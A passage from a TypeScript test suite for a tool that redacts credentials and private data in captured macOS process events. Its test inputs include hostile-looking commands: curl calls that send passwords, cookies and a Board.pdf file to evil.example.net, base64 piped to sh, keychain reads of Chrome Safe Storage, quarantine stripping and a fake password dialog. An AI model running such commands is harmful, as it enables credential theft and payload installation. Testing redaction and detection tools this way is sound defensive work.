      ['/bin/sh', ['sh', '-c', '"$X"y --password pw9'], '/'],
    ];
    // Single-dash password options of admin tools, and secret words inside an option's name (camelCase or dashed).
    const single: [string, string[]][] = [
      ['/usr/sbin/sysadminctl', ['sysadminctl', '-adminUser', 'jdoe', '-adminPassword', 'adm1n', '-secureTokenOn', 'bob', '-password', '-']],
      ['/usr/sbin/sysadminctl', ['sysadminctl', '-addUser', 'bob', '-password', 'b0bpw', '-admin']],
      ['/usr/sbin/sysadminctl', ['sysadminctl', '-newPassword', 'n3wpw', '-oldPassword', '0ldpw']],
      ['/usr/local/bin/tool', ['tool', '-password', 'pw10', '--db-password', 'pw11', '-apiKey', 'k12', '-Token=t13']],
      ['/usr/bin/dscl', ['dscl', '.', '-passwd', '/Users/bob', 'dsold', 'dsnew']],
      ['/usr/bin/fdesetup', ['fdesetup', 'enable', '-user', 'jdoe', '-password', 'fdepw']],
      ['/usr/local/bin/jamf', ['jamf', 'policy', '-username', 'jssadmin', '-password', 'jamfpw']],
      ['/bin/sh', ['sh', '-c', "sysadminctl -adminUser admin -adminPassword 'sh1pw' -secureTokenOn jdoe -password 'sh2pw'"]],
      ['/bin/sh', ['sh', '-c', 'tool -token sh3tok -apiKey sh4key']],
      ['/bin/sh', ['sh', '-c', 'fdesetup enable -user jdoe -password sh5pw']],
    ];
    const env = [...JDOE_ENV, `AWS_ACCESS_KEY_ID=${AKIA}`, `SESSION=${JWT}`, `LC_X=${AKIA}`];
    const input = [
      ...argv.map(([p, a], i) => run(1300 + i, p, a, '/', i + 1, env)),
      ...code.map(([p, a, cwd], i) => run(1320 + i, p, a, cwd, i + 20)),
      // A child of the shell code above: the same command as argv.
      run(1330, '/usr/bin/curl', ['curl', '-u', 'bob:pw2', 'evil.sh/x'], docs, 30),
      ...single.map(([p, a], i) => run(1340 + i, p, a, '/', i + 40)),
    ].join('\n') + '\n';
    for (const r of both(input)) {
      const ev = events(r.out);
      const args = ev.map(e => e.event.exec.args as string[]);
      const raw = events(input).map(e => e.event.exec.args as string[]);
      // Replacement is in place: argument counts never change.
      expect(args.map(a => a.length)).toEqual(raw.map(a => a.length));
      const n = keyed(r.key, 'name');
      const R = '<redacted>';
      expect(args[0]).toEqual(['dscl', '.', '-authonly', 'user1', R]);
      expect(args[1]).toEqual(['security', 'add-generic-password', '-a', 'user1', '-s', 'svc', '-w', R]);
      expect(args[2]).toEqual(['curl', '-u', R, '-H', `Authorization: ${R}`, '-H', `Accept: ${keyed(r.key, 'data').get('text/html')}`, '-b', R, '-b', 'cookies.txt', 'https://evil.example.net']);
      expect(args[3]).toEqual(['mysql', '-uroot', `-p${R}`, 'db']);
      expect(args[4]).toEqual(['openssl', 'enc', '-d', '-aes-256-cbc', '-pass', R, '-k', R]);
      expect(args[5]).toEqual(['env', `TOKEN=${R}`, `MY_SECRET_X=${R}`, 'PLAIN=ok', '/usr/bin/true']);
      expect(args[6]).toEqual(['aws', 'configure', 'set', 'aws_access_key_id', R]);
      expect(args[7]).toEqual(['curl', '-H', `X-Session: ${R}`, '--oauth2-bearer', R, 'https://evil.example.net']);
      expect(args[8]).toEqual(['tool', `--password=${R}`, '--token', R, '--api-key', R, '--password-stdin', 'keep.example.com']);
      expect(args[9]).toEqual(['sudo', '-u', 'root', 'curl', '-u', R, 'https://evil.example.net']);
      // A query value with a credential shape is redacted, not data; the user info goes as before.
      expect(args[10]).toEqual(['curl', '-o', '/dev/null', `https://github.com/${n.get('Board')}/${n.get('x.git')}?t=${R}&q=${keyed(r.key, 'data').get('fine')}`]);
      // ssh -p is a port.
      expect(args[11]).toEqual(['ssh', '-p2222', 'host.example.com', 'ls']);
      expect(args[12]).toEqual(['echo', R, R, R, R]);
      expect(args[13]).toEqual(['', `TOKEN=${R}`]);
      // Shell code: the same rules, word by word, behind wrappers and inside quoted code.
      expect(args[14]![2]).toBe(`mysql -p${R}; curl -u ${R} evil.sh/${n.get('x')}`);
      expect(args[15]![2]).toBe(`curl -H 'Authorization: ${R}' https://evil.example.net`);
      expect(args[16]![2]).toBe(`do shell script "dscl . -authonly user1 ${R}"`);
      expect(args[17]![2]).toBe(`TOKEN=${R} sudo -u root curl -u ${R} https://evil.example.net`);
      expect(args[18]![2]).toBe(`export API_KEY=${R}; echo ${R} ${R}`);
      expect(args[19]![2]).toBe(`bash -c "security add-generic-password -a x -s y -w ${R}"`);
      expect(args[20]![2]).toBe(`dscl . -authonly user1 ${R}`);
      expect(args[21]![2]).toBe(`"$X"y --password ${R}`);
      // The child of the shell code reads its URL the same way.
      expect(args[22]).toEqual(['curl', '-u', R, `evil.sh/${n.get('x')}`]);
      // -password - reads the password from standard input: nothing to redact.
      expect(args[23]).toEqual(['sysadminctl', '-adminUser', 'user1', '-adminPassword', R, '-secureTokenOn', 'bob', '-password', '-']);
      expect(args[24]).toEqual(['sysadminctl', '-addUser', 'bob', '-password', R, '-admin']);
      expect(args[25]).toEqual(['sysadminctl', '-newPassword', R, '-oldPassword', R]);
      expect(args[26]).toEqual(['tool', '-password', R, '--db-password', R, '-apiKey', R, `-Token=${R}`]);
      // dscl's -passwd names the account first: it is cleaned as an account, only the passwords go.
      expect(args[27]).toEqual(['dscl', '.', '-passwd', `/Users/${keyed(r.key, 'user').get('bob')}`, R, R]);
      expect(args[28]).toEqual(['fdesetup', 'enable', '-user', 'user1', '-password', R]);
      expect(args[29]).toEqual(['jamf', 'policy', '-username', 'jssadmin', '-password', R]);
      expect(args[30]![2]).toBe(`sysadminctl -adminUser admin -adminPassword '${R}' -secureTokenOn user1 -password '${R}'`);
      expect(args[31]![2]).toBe(`tool -token ${R} -apiKey ${R}`);
      expect(args[32]![2]).toBe(`fdesetup enable -user user1 -password ${R}`);
      const envOut = ev[0]!.event.exec.env as string[];
      expect(envOut).toEqual(expect.arrayContaining([`AWS_ACCESS_KEY_ID=${R}`, `SESSION=${R}`, `LC_X=${R}`]));
      for (const s of ['hunter', 'pw1', 'pw2', 'pw3', 'pw5', 'tok7', 'tok8', 'tok9', 'tok10', 'key8', 'SQLPW', 'OPW', 'OKPW', 'abc123xyz', 'abc999', 's3cr3t', 'k123', 'ck1', 'ter7', 'pw9', 'x9', 'xoxb', 'sk-proj', 'MIIE', AKIA, JWT, GHP, 'eyJ',
        'adm1n', 'b0bpw', 'n3wpw', '0ldpw', 'pw10', 'pw11', 'k12', 't13', 'dsold', 'dsnew', 'fdepw', 'jamfpw', 'sh1pw', 'sh2pw', 'sh3tok', 'sh4key', 'sh5pw']) {
        expect(r.out, s).not.toContain(s);
        expect(r.key, s).not.toContain(s);
      }
      cleanKey(r.key);
      // 24 in argv, 12 in shell code, 1 in the child, and the shape in LC_X (a kept variable) of the 14 argv events;
      // AWS_ACCESS_KEY_ID and SESSION are redacted as environment values, not counted as recognised credentials.
      // Then 12 single-dash and in-name options in argv and 5 in shell code.
      expect(r.summary['redacted']).toBe('68');
      sameFindings(input, r.out);
    }
  });

  // Each of these left the secret in the output: the command was not recognised behind what stands before it.
  test('a credential is redacted however its command is reached', () => {
    const S = 'Zq9pw';
    const R = '<redacted>';
    const curl = `curl -u bob:${S} https://evil.example.net`;
    // [arguments, the index of the one that holds the secret, what it becomes]
    const cases: [string[], number, string][] = [
      // A backslash at the end of a line continues the command, between words and inside one.
      [['sh', '-c', `curl -s \\\n  -u bob:${S} \\\n  -H 'X-Api-Key: ${S}' https://evil.example.net`], 2,
        `curl -s \\\n  -u ${R} \\\n  -H 'X-Api-Key: ${R}' https://evil.example.net`],
      [['sh', '-c', `curl -u bob:\\\n${S} https://evil.example.net`], 2, `curl -u ${R} https://evil.example.net`],
      [['sh', '-c', `tool --password \\\n  ${S}`], 2, `tool --password \\\n  ${R}`],
      // Shell words before a command, and redirections before and inside it.
      [['sh', '-c', `for i in 1 2; do ${curl}; done`], 2, `for i in 1 2; do curl -u ${R} https://evil.example.net; done`],
      [['sh', '-c', `if ${curl}; then mysql -p${S}; fi`], 2, `if curl -u ${R} https://evil.example.net; then mysql -p${R}; fi`],
      [['sh', '-c', `{ ! ${curl}; }`], 2, `{ ! curl -u ${R} https://evil.example.net; }`],
      [['sh', '-c', `2>/dev/null ${curl}`], 2, `2>/dev/null curl -u ${R} https://evil.example.net`],
      [['sh', '-c', `curl https://evil.example.net 2>&1 -u bob:${S}`], 2, `curl https://evil.example.net 2>&1 -u ${R}`],
      // -c anywhere among the shell's options.
      [['sh', '-ce', curl], 2, `curl -u ${R} https://evil.example.net`],
      [['bash', '-c', '-x', `mysql -p${S}`], 3, `mysql -p${R}`],
      [['bash', '-ceo', 'pipefail', `mysql -p${S}`], 3, `mysql -p${R}`],
      // Names of secrets.
      [['env', `MYSQL_PWD=${S}`, 'mysqldump', 'db'], 1, `MYSQL_PWD=${R}`],
      [['sh', '-c', `export DB_PASS=${S}`], 2, `export DB_PASS=${R}`],
      [['gpg', '--passphrase', S, '-c', 'f'], 2, R],
      [['tool', `--pass=${S}`], 1, `--pass=${R}`],
      [['tool', '--secret-key', S], 2, R],
      // zip's -P at the end of a cluster.
      [['unzip', '-oP', S, 'a.zip'], 2, R],
      [['zip', `-rP${S}`, 'a.zip', 'd'], 1, `-rP${R}`],
      // Programs that run another one.
      [['find', '.', '-exec', 'curl', '-u', `bob:${S}`, 'https://evil.example.net', ';'], 5, R],
      [['launchctl', 'asuser', '501', 'curl', '-u', `bob:${S}`, 'https://evil.example.net'], 5, R],
      [['docker', 'exec', '-i', 'db', 'mysql', `-p${S}`], 5, `-p${R}`],
      // Not secrets: the folder variables, a script's own -c, and an option that only starts like one.
      [['env', 'PWD=/usr/bin', 'OLDPWD=/usr/lib', 'ls'], 1, 'PWD=/usr/bin'],
      [['tool', '--passthrough', 'yes'], 2, 'yes'],
    ];
    const input = cases.map(([args], i) => run(1400 + i, `/usr/bin/${args[0]}`, args, '/', i + 1)).join('\n') + '\n';
    for (const r of both(input)) {
      const out = events(r.out).map(e => e.event.exec.args as string[]);
      cases.forEach(([args, at, want], i) => {
        expect(out[i]!.length, args.join(' ')).toBe(args.length);
        expect(out[i]![at], args.join(' ')).toBe(want);
      });
      expect(r.out).not.toContain(S);
      expect(r.key).not.toContain(S);
      cleanKey(r.key);
      sameFindings(input, r.out);
    }
  });

  // mount_smbfs and the like take //[DOMAIN;]user:password@host/share, a URL without its scheme.
  test('user info in a //user:password@host/share authority is redacted, in argv and in shell code', () => {
    const input = [
      run(1360, '/sbin/mount_smbfs', ['mount_smbfs', '//ACME;jane:Pa$$w0rd@fs01.acme.corp/Board', '/Volumes/x'], '/', 1),
      run(1361, '/sbin/mount_smbfs', ['mount_smbfs', '//jane:pw7@fs01/Board', '/Volumes/x'], '/', 2),
      run(1362, '/sbin/mount_smbfs', ['mount_smbfs', '//jane:Summer2026@fs01.acme.com/Board', '/Volumes/x'], '/', 3),
      run(1363, '/sbin/mount_smbfs', ['mount_smbfs', '//jane:p#s!s@fs01:445/Board', '/Volumes/x'], '/', 4),
      run(1364, '/bin/sh', ['sh', '-c', "mount_smbfs '//ACME;jane:Pa$$w0rd@fs01.acme.corp/Board' /Volumes/x"], '/', 5),
      run(1365, '/bin/sh', ['sh', '-c', 'mount_smbfs //jane:Summer2026@fs01.acme.com/Board /Volumes/x'], '/', 6),
      // Unquoted, the ; splits the command, but the authority is one string all the same.
      run(1366, '/bin/sh', ['sh', '-c', 'mount_smbfs //ACME;jane:pw8@fs01/Board /Volumes/x'], '/', 7),
    ].join('\n') + '\n';
    for (const r of both(input, ['-D', 'acme.com'])) {
      const args = events(r.out).map(e => e.event.exec.args as string[]);
      const share = '//<redacted>@host\\d+\\.internal\\.invalid(?::445)?/[a-z]+\\d+';
      for (const i of [0, 1, 2, 3]) expect(args[i]![1], String(i)).toMatch(new RegExp(`^${share}$`));
      expect(args[3]![1]).toContain(':445/');
      expect(args[4]![2]).toMatch(new RegExp(`^mount_smbfs '${share}' /Volumes/vol\\d+$`));
      for (const i of [5, 6]) expect(args[i]![2], String(i)).toMatch(new RegExp(`^mount_smbfs ${share} /Volumes/vol\\d+$`));
      for (const v of ['jane', 'ACME', 'Pa$$', 'w0rd', 'pw7', 'pw8', 'Summer2026', 'p#s', 'fs01', 'acme']) {
        expect(r.out, v).not.toContain(v);
        expect(parseKey(r.key).filter(k => k.kind !== 'host').map(k => k.real).join('\n'), v).not.toContain(v);
      }
      expect(keyed(r.key, 'email').size).toBe(0);
      cleanKey(r.key);
      expect(r.summary['redacted']).toBe('7');
      sameFindings(input, r.out);
    }
  });

  // A header's name says what it is; its value can name a deal. Name: text is a header only in curl's and wget's headers.
  test('a curl or wget header keeps its name and maps its value as data; Name: text elsewhere is text like any other', () => {
    const url = 'https://x.example.com';
    const input = [
      run(1370, '/usr/bin/curl', ['curl', '-H', 'X-Acme-Deal: Falcon-Closing', url], docs, 1),
      run(1371, '/usr/bin/curl', ['curl', '-HX-Acme-Deal: Falcon-Closing', '--header', 'Accept: text/html', url], '/', 2),
      run(1372, '/usr/local/bin/wget', ['wget', '--header=X-Acme-Deal: Falcon-Closing', '--header', 'Cookie: s=wgck1', url], docs, 3),
      run(1373, '/bin/sh', ['sh', '-c', `curl -H 'X-Acme-Deal: Falcon-Closing' ${url}`], docs, 4),
      run(1374, '/bin/sh', ['sh', '-c', `wget '--header=X-Acme-Deal: Falcon-Closing' ${url}`], docs, 5),
      // A commit message is one value however it starts: under a cleaned cwd, a name in the key.
      run(1375, '/usr/bin/git', ['git', 'commit', '-m', 'Note: Falcon closing moved to Friday'], docs, 6),
      run(1376, '/usr/bin/git', ['git', 'commit', '-m', 'Falcon closing moved to Friday'], docs, 7),
      run(1377, '/usr/bin/git', ['git', 'commit', '-m', 'feat: add Project Falcon dataroom export'], docs, 8),
    ].join('\n') + '\n';
    const R = '<redacted>';
    for (const r of both(input)) {
      const args = events(r.out).map(e => e.event.exec.args as string[]);
      const d = keyed(r.key, 'data');
      const n = keyed(r.key, 'name');
      const deal = d.get('Falcon-Closing');
      expect(deal).toMatch(/^data\d+$/);
      expect(args[0]).toEqual(['curl', '-H', `X-Acme-Deal: ${deal}`, url]);
      expect(args[1]).toEqual(['curl', `-HX-Acme-Deal: ${deal}`, '--header', `Accept: ${d.get('text/html')}`, url]);
      expect(args[2]).toEqual(['wget', `--header=X-Acme-Deal: ${deal}`, '--header', `Cookie: ${R}`, url]);
      expect(args[3]![2]).toBe(`curl -H 'X-Acme-Deal: ${deal}' ${url}`);
      expect(args[4]![2]).toBe(`wget '--header=X-Acme-Deal: ${deal}' ${url}`);
      for (const [i, m] of [[5, 'Note: Falcon closing moved to Friday'], [6, 'Falcon closing moved to Friday'], [7, 'feat: add Project Falcon dataroom export']] as const) {
        expect(n.get(m), m).toMatch(/^name\d+$/);
        expect(args[i]).toEqual(['git', 'commit', '-m', n.get(m)]);
      }
      expect(r.out).not.toMatch(/Falcon|wgck1|text\/html/);
      expect(r.key).not.toContain('wgck1');
      cleanKey(r.key);
      expect(r.summary['redacted']).toBe('1');
      sameFindings(input, r.out);
    }
  });

  test('the rules\' flags survive', () => {
    const input = [
      run(1400, '/usr/bin/security', ['security', 'find-generic-password', '-s', 'Chrome Safe Storage', '-w'], '/', 1),
      run(1401, '/usr/bin/security', ['security', 'find-generic-password', '-w', '-s', 'Chrome Safe Storage', 'login.keychain'], '/', 2),
      run(1402, '/usr/bin/security', ['security', 'find-internet-password', '-s', 'example.com', '-p', '/x', '-w'], '/', 3),
      run(1403, '/usr/bin/dscl', ['dscl', '.', '-authonly', 'jdoe', 'hunter2'], '/', 4),
      run(1404, '/usr/bin/osascript', ['osascript', '-e', 'display dialog "Update needed" default answer "" with hidden answer'], '/', 5),
      run(1405, '/usr/bin/base64', ['base64', '-d', '-i', '/tmp/p.b64'], '/', 6),
      run(1406, '/usr/bin/openssl', ['openssl', 'enc', '-d', '-aes-256-cbc', '-pass', 'pass:OPW', '-in', '/tmp/p.bin'], '/', 7),
      run(1407, '/usr/bin/xattr', ['xattr', '-d', 'com.apple.quarantine', '/tmp/x.app'], '/', 8),
      // The word password inside a dialog's text is not do shell script's password parameter.
      run(1408, '/usr/bin/osascript', ['osascript', '-e', 'display dialog "Enter your password " default answer "" with hidden answer'], '/', 9),
      run(1409, '/usr/bin/osascript', ['osascript', '-e', 'display dialog "macOS needs your password" with hidden answer default answer ""'], '/', 10),
    ].join('\n') + '\n';
    for (const r of both(input)) {
      const args = events(r.out).map(e => e.event.exec.args as string[]);
      expect(args[0]).toEqual(['security', 'find-generic-password', '-s', 'Chrome Safe Storage', '-w']);
      expect(args[1]).toEqual(['security', 'find-generic-password', '-w', '-s', 'Chrome Safe Storage', 'login.keychain']);
      expect(args[2]).toEqual(['security', 'find-internet-password', '-s', 'example.com', '-p', '/x', '-w']);
      expect(args[3]).toEqual(['dscl', '.', '-authonly', 'user1', '<redacted>']);
      expect(args[4]).toEqual(['osascript', '-e', 'display dialog "Update needed" default answer "" with hidden answer']);
      expect(args[5]!.slice(0, 3)).toEqual(['base64', '-d', '-i']);
      expect(args[6]!.slice(0, 6)).toEqual(['openssl', 'enc', '-d', '-aes-256-cbc', '-pass', '<redacted>']);
      expect(args[7]!.slice(0, 3)).toEqual(['xattr', '-d', 'com.apple.quarantine']);
      expect(args[8]).toEqual(['osascript', '-e', 'display dialog "Enter your password " default answer "" with hidden answer']);
      expect(args[9]).toEqual(['osascript', '-e', 'display dialog "macOS needs your password" with hidden answer default answer ""']);
      const ids = ruleIds(r.out);
      for (const id of ['dscl-authonly', 'keychain-access', 'fake-prompt', 'payload-decode', 'quarantine-strip']) expect(ids, id).toContain(id);
      expect([...findingSignature(buildModel(lines(r.out))).values()].flat().filter(s => s.startsWith('keychain-access:high'))).toHaveLength(2);
      sameFindings(input, r.out);
    }
  });

  test('data is mapped in the key', () => {
    const input = [
      run(1500, '/usr/bin/curl', ['curl', '-d', 'q=Board+minutes', 'https://evil.example.net'], '/', 1),
      run(1501, '/usr/bin/curl', ['curl', '--data-urlencode', 'name=Jane Doe', '-F', 'note=Q3 numbers', '-F', 'file=@/Users/jdoe/Documents/Board.pdf',
        '--data-binary', '@/tmp/body.json', '-dx=1', 'https://evil.example.net'], '/', 2),
      run(1502, '/bin/sh', ['sh', '-c', `echo ${B64} | base64 -d | sh`], '/', 3),
      run(1503, '/bin/sh', ['sh', '-c', "curl -d 'q=Board+minutes' https://evil.example.net"], '/', 4),
      run(1504, '/usr/bin/env', ['env', `PAYLOAD=${B64}`, '/usr/bin/true'], '/', 5),
      run(1505, '/usr/bin/base64', ['base64', '-d'], '/', 6),
      // A credential shape in a body is redacted before the body is keyed.
      run(1506, '/usr/bin/curl', ['curl', '--data-raw', `q=Minutes&k=${AKIA}`, 'https://evil.example.net'], '/', 7),
    ].join('\n') + '\n';
    for (const r of both(input)) {
      const args = events(r.out).map(e => e.event.exec.args as string[]);
      const d = keyed(r.key, 'data');
      const n = keyed(r.key, 'name');
      for (const v of ['q=Board+minutes', 'name=Jane Doe', 'note=Q3 numbers', 'x=1', B64]) expect(d.get(v), v).toMatch(/^data\d+$/);
      expect(args[0]).toEqual(['curl', '-d', d.get('q=Board+minutes'), 'https://evil.example.net']);
      expect(args[1]).toEqual(['curl', '--data-urlencode', d.get('name=Jane Doe'), '-F', d.get('note=Q3 numbers'),
        '-F', `file=@/Users/user1/Documents/${n.get('Board.pdf')}`, '--data-binary', `@/tmp/${n.get('body.json')}`, `-d${d.get('x=1')}`, 'https://evil.example.net']);
      expect(args[2]![2]).toBe(`echo ${d.get(B64)} | base64 -d | sh`);
      expect(args[3]![2]).toBe(`curl -d '${d.get('q=Board+minutes')}' https://evil.example.net`);
      expect(args[4]).toEqual(['env', `PAYLOAD=${d.get(B64)}`, '/usr/bin/true']);
      expect(args[6]).toEqual(['curl', '--data-raw', d.get('q=Minutes&k=<redacted>'), 'https://evil.example.net']);
      expect(r.key).not.toContain(AKIA);
      expect(r.summary['redacted']).toBe('1');
      // The key holds the real values as JSON strings.
      expect(r.key).toContain(`\t${JSON.stringify('q=Board+minutes')}\n`);
      expect(r.out).not.toMatch(/Board|Jane|Q3 numbers|Y3VybC|Minutes/);
      cleanKey(r.key);
      sameFindings(input, r.out);
    }
  });

  test('hashes and IDs are not data', () => {
    const cache = `/Users/jdoe/Library/Caches/com.x/${HEX40}.db`;
    const uuid = '/var/folders/ab/cdef/T/3F2504E0-4F89-11D3-9A0C-0305E82C3301/x.txt';
    const uuidLower = '/private/var/folders/ab/cdef/T/3f2504e0-4f89-11d3-9a0c-0305e82c3301/y.txt';
    const id = 'com.example.verylongbundleidentifiername.helper';
    const helper = esProc({ pid: 1610, path: '/Applications/X.app/Contents/MacOS/X Helper', signingId: id, teamId: 'ABCDE12345', ppid: 300 });
    const input = [
      esCreate(zsh, { path: cache }, 1),
      esCreate(zsh, { path: uuid }, 2),
      esCreate(zsh, { path: uuidLower }, 3),
      run(1600, '/bin/rm', ['rm', cache, uuid, uuidLower], '/', 4),
      run(1601, '/bin/sh', ['sh', '-c', `rm ~/Library/Caches/com.x/${HEX40}.db ${uuid}`], '/', 5),
      run(1602, '/bin/launchctl', ['launchctl', 'kickstart', `gui/501/${id}`], '/', 6),
      run(1603, '/usr/bin/open', ['open', '-b', id, '--args', '--disable-background-timer-throttling'], '/', 7),
      esExec(child(1609), helper, { args: ['X Helper', '--type=renderer', `--enable-features=${'AutofillServerCommunication'}`], cwd: '/', env: JDOE_ENV, seq: 8 }),
    ].join('\n') + '\n';
    for (const r of both(input)) {
      expect(keyed(r.key, 'data').size, r.key).toBe(0);
      const ev = events(r.out);
      expect(ev[0]!.process.cdhash).toBe('6F8527C5F41B804E4C90BF31A969ACF8C4694EE6');
      expect(ev[0]!.event.create.destination.existing_file.path).toBe(`/Users/user1/Library/Caches/com.x/${keyed(r.key, 'name').get(`${HEX40}.db`)}`);
      expect(ev[5]!.event.exec.args).toEqual(['launchctl', 'kickstart', `gui/501/${id}`]);
      expect(ev[6]!.event.exec.args).toEqual(['open', '-b', id, '--args', '--disable-background-timer-throttling']);
      expect(ev[7]!.event.exec.target.signing_id).toBe(id);
      sameFindings(input, r.out);
    }
  });

  test('ssh remote commands, AppleScript passwords and bearer tokens are redacted', () => {
    const input = [
      run(1660, '/usr/bin/ssh', ['ssh', '-p', '2222', 'db.example.com', 'mysql', '-pRemotePW', 'prod'], '/', 1),
      run(1661, '/usr/bin/ssh', ['ssh', 'db.example.com', 'curl -u bob:pw11 https://evil.example.net'], '/', 2),
      run(1662, '/usr/bin/osascript', ['osascript', '-e', 'do shell script "whoami" user name "jdoe" password "Pa55 word" with administrator privileges'], '/', 3),
      run(1663, '/usr/bin/git', ['git', '-c', 'http.extraHeader=Authorization: Bearer tokABCDEF123', 'clone', 'https://github.com/x/y.git'], '/', 4),
    ].join('\n') + '\n';
    for (const r of both(input)) {
      const args = events(r.out).map(e => e.event.exec.args as string[]);
      const R = '<redacted>';
      expect(args[0]).toEqual(['ssh', '-p', '2222', 'db.example.com', 'mysql', `-p${R}`, 'prod']);
      expect(args[1]).toEqual(['ssh', 'db.example.com', `curl -u ${R} https://evil.example.net`]);
      expect(args[2]![2]).toBe(`do shell script "whoami" user name "user1" password "${R}" with administrator privileges`);
      expect(args[3]![2]).toBe(`http.extraHeader=Authorization: Bearer ${R}`);
      expect(r.out).not.toMatch(/RemotePW|pw11|Pa55|tokABC/);
      expect(r.key).not.toMatch(/RemotePW|pw11|Pa55|tokABC/);
      expect(r.summary['redacted']).toBe('4');
      sameFindings(input, r.out);
    }
  });

  test('a token needs its context, a run in a URL is keyed once, and wrappers keep their own options', () => {
    const app = '/Users/jdoe/Downloads/Ring Bearer Installer.app/Contents/MacOS/Installer';
    const RUN = 'Y3VybCAtcyBodHRwczovL2V2aWwuZXhhbXBsZS5uZXQvc3RhZ2UyIHwgc2g';
    const url = `https://evil.example.net/p?sig=${RUN}%3D`;
    const input = [
      esExec(child(1670), userProc(1670, app), { args: [app, '--mode', 'Bearer authentication failed'], cwd: '/', env: JDOE_ENV, seq: 1 }),
      run(1671, '/bin/sh', ['sh', '-c', 'echo "Bearer authentication failed for jdoe"'], '/', 2),
      run(1672, '/usr/bin/open', ['open', url], '/', 3),
      run(1673, '/bin/sh', ['sh', '-c', `curl -o /dev/null "${url}"`], '/', 4),
      run(1674, '/usr/bin/curl', ['curl', '-o', '/dev/null', url], '/', 5),
      run(1675, '/usr/bin/true', ['true'], '/', 6, [...JDOE_ENV, '/Users/jdoe/Board minutes=1']),
      run(1676, '/usr/local/bin/sshpass', ['sshpass', '-p', 'pw12', 'ssh', '-p', '2222', 'host.example.com'], '/', 7),
      run(1677, '/usr/bin/ssh', ['ssh', 'host.example.com', 'TOKEN=t13', 'make'], '/', 8),
    ].join('\n') + '\n';
    for (const r of both(input)) {
      const ev = events(r.out);
      const args = ev.map(e => e.event.exec.args as string[]);
      const R = '<redacted>';
      const cleanedApp = ev[0]!.event.exec.target.executable.path as string;
      expect(cleanedApp).toBe('/Users/user1/Downloads/Ring Bearer Installer.app/Contents/MacOS/Installer');
      expect(args[0]).toEqual([cleanedApp, '--mode', 'Bearer authentication failed']);
      expect(args[1]![2]).toBe('echo "Bearer authentication failed for user1"');
      const d = keyed(r.key, 'data');
      const sig = `https://evil.example.net/${keyed(r.key, 'name').get('p')}?sig=${d.get(`${RUN}%3D`)}`;
      expect(args[2]).toEqual(['open', sig]);
      expect(args[3]![2]).toBe(`curl -o /dev/null "${sig}"`);
      expect(args[4]).toEqual(['curl', '-o', '/dev/null', sig]);
      expect(ev[5]!.event.exec.env).toContain(R);
      expect(args[6]).toEqual(['sshpass', '-p', R, 'ssh', '-p', '2222', 'host.example.com']);
      expect(args[7]).toEqual(['ssh', 'host.example.com', `TOKEN=${R}`, 'make']);
      expect(r.out).not.toMatch(/Board|pw12|t13|Y3VybC/);
      cleanKey(r.key);
      expect(r.summary['redacted']).toBe('2');
      sameFindings(input, r.out);
    }
  });

  test('a credential shape in a path is redacted where it stands, and the path keeps its shape', () => {
    const input = [
      esCreate(zsh, { path: `/tmp/${AKIA}.txt` }, 1),
      esCreate(zsh, { path: `/Users/jdoe/Documents/${AKIA}/notes.txt` }, 2),
      esCreate(zsh, { dir: '/Users/jdoe/Documents', filename: `${GHP}.pem` }, 3),
      run(1650, '/bin/cat', ['cat', `${AKIA}/notes.txt`, `/tmp/${AKIA}.txt`], docs, 4, [...JDOE_ENV.filter(e => !e.startsWith('PWD')), `PWD=/tmp/${AKIA}.txt`]),
      run(1651, '/bin/sh', ['sh', '-c', `cat ${AKIA}/notes.txt /tmp/${AKIA}.txt`], docs, 5),
    ].join('\n') + '\n';
    for (const r of both(input)) {
      const ev = events(r.out);
      const R = '<redacted>';
      const notes = keyed(r.key, 'name').get('notes.txt');
      expect(ev[0]!.event.create.destination.existing_file.path).toBe(`/tmp/${R}.txt`);
      expect(ev[1]!.event.create.destination.existing_file.path).toBe(`/Users/user1/Documents/${R}/${notes}`);
      expect(ev[2]!.event.create.destination.new_path.filename).toBe(`${R}.pem`);
      expect(ev[3]!.event.exec.args).toEqual(['cat', `${R}/${notes}`, `/tmp/${R}.txt`]);
      expect(ev[3]!.event.exec.env).toContain(`PWD=/tmp/${R}.txt`);
      expect(ev[4]!.event.exec.args[2]).toBe(`cat ${R}/${notes} /tmp/${R}.txt`);
      expect(r.out).not.toMatch(/AKIA|ghp_/);
      expect(r.key).not.toMatch(/AKIA|ghp_/);
      cleanKey(r.key);
      sameFindings(input, r.out);
    }
  });

  // Review round 1, I6: the characters the cleaner uses as markers (U+0001, U+0002) in a capture are U+FFFD before any
  // step, so they cannot hide a credential or a body.
  test('marker characters in a capture are replaced before cleaning', () => {
    const input = [
      run(1800, '/usr/local/bin/tool', ['tool', '--password=a\u0002pwSS'], '/', 1),
      run(1801, '/usr/bin/curl', ['curl', '-d', 'q=Board\u0002TT', 'https://evil.example.net'], '/', 2),
      run(1802, '/bin/echo', ['echo', 'x\u0001y'], '/', 3),
    ].join('\n') + '\n';
    for (const r of both(input)) {
      const args = events(r.out).map(e => e.event.exec.args as string[]);
      const d = keyed(r.key, 'data');
      expect(args[0]).toEqual(['tool', '--password=<redacted>']);
      expect(args[1]).toEqual(['curl', '-d', d.get('q=Board\ufffdTT'), 'https://evil.example.net']);
      expect(args[2]).toEqual(['echo', 'x\ufffdy']);
      expect(r.out).not.toMatch(/pwSS|Board|[\u0001\u0002]/);
      cleanKey(r.key);
      sameFindings(input, r.out);
    }
  });

  // Review round 1, I1: a word with quotes in part of it, or backslashes, is read as the shell reads it.
  test('partly quoted shell words are read unquoted', () => {
    const E = 'https://evil.example.net';
    const code = [
      "mysql -p'S3cretA' db",
      'export DB_PASSWORD="hunter2B"; ./run',
      `curl --password='pwCC' ${E}`,
      "TOKEN='tokDD' make",
      'sudo -u root mysql --password="pwJJ" db',
      `curl -u bob:"p wQQ" ${E}`,
      `curl -u "bob:p\\$wRR" ${E}`,
      `curl -H "Authorization: Bearer tokOO12345" -d "{\\"a\\":1}" ${E}`,
      'mysql -p"pwPP" db',
      `curl -u 'bob':pwUU -H 'Cookie: '"s=ckVV" ${E}`,
    ];
    const input = [
      ...code.map((c, i) => run(1810 + i, '/bin/sh', ['sh', '-c', c], '/', i + 1)),
      run(1830, '/usr/bin/osascript', ['osascript', '-e', 'do shell script "mysql -p\'pwNN\' db"'], '/', 20),
    ].join('\n') + '\n';
    for (const r of both(input)) {
      const args = events(r.out).map(e => e.event.exec.args as string[]);
      const R = '<redacted>';
      expect(args.map(a => a[2])).toEqual([
        `mysql -p${R} db`,
        `export DB_PASSWORD=${R}; ./run`,
        `curl --password=${R} ${E}`,
        `TOKEN=${R} make`,
        `sudo -u root mysql --password=${R} db`,
        `curl -u ${R} ${E}`,
        `curl -u ${R} ${E}`,
